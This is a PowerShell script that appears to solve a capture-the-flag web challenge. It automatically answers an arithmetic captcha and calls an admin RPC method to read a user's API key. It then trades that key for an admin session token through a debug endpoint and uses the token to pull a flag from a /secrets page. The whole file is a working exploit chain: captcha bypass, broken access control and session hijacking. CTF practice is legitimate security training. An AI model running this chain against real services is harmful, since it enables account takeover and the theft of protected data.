$tok="2d893dc43615fb9e1709c890a47be3debadfdf67272c42d916eb2bbcbe33d972"
$b="http://challenge.tcshackquest.com:34912"
$cookieH=@{Cookie="session_token=$tok"}
function ToNum($s){ if($s -match '^0[xX]'){[int64][Convert]::ToInt64($s.Substring(2),16)}else{[int64]$s} }
function Get-DToken{
  $j=Invoke-RestMethod -Uri "$b/_discovery/captcha" -Headers $cookieH
  $id=$j.challengeId
  $txt=(-join ([regex]::Matches($j.imageRaw,'<text[^>]*>(.*?)</text>')|%{$_.Groups[1].Value})).Trim()
  $m=[regex]::Match($txt,'(0[xX][0-9A-Fa-f]+|\d+)\s*(mod|XOR|AND|OR|xor|and|or|<<|>>|[\+\-\*/%])\s*(0[xX][0-9A-Fa-f]+|\d+)')
  $x=ToNum $m.Groups[1].Value;$op=$m.Groups[2].Value;$y=ToNum $m.Groups[3].Value
  switch -regex ($op){'^(mod|%)$'{$r=$x%$y};'^(XOR|xor)$'{$r=$x-bxor$y};'^(AND|and)$'{$r=$x-band$y};'^(OR|or)$'{$r=$x-bor$y};'^<<$'{$r=$x-shl$y};'^>>$'{$r=$x-shr$y};'^\+$'{$r=$x+$y};'^-$'{$r=$x-$y};'^\*$'{$r=$x*$y};'^/$'{$r=[math]::Floor($x/$y)}}
  $payload=@{challengeId=$id;answer=$r}|ConvertTo-Json
  (Invoke-RestMethod -Uri "$b/_discovery/captcha/verify" -Method Post -Headers $cookieH -ContentType "application/json" -Body $payload).'X-Discovery-Token'
}
function RPC($method,$params){
  $dt=Get-DToken
  $h=@{Authorization="Bearer $tok";"X-Discovery-Token"=$dt;Cookie="session_token=$tok"}
  $body=@{jsonrpc="2.0";method=$method;params=$params;id=1}|ConvertTo-Json -Depth 8
  Invoke-RestMethod -Uri "$b/api/rpc" -Method Post -Headers $h -ContentType "application/json" -Body $body
}
$ak=(RPC "admin.getUserDetails" @{userId=1}).result.apiKey
$admin=(RPC "debug.getSessionToken" @{apiKey=$ak}).result.sessionToken
$flag=(curl.exe -s -H "Cookie: session_token=$admin" "$b/secrets" | Select-String -Pattern "HQ11\{[^}]+\}").Matches.Value
"FLAG: $flag"; Set-Clipboard $flag; "(copied)"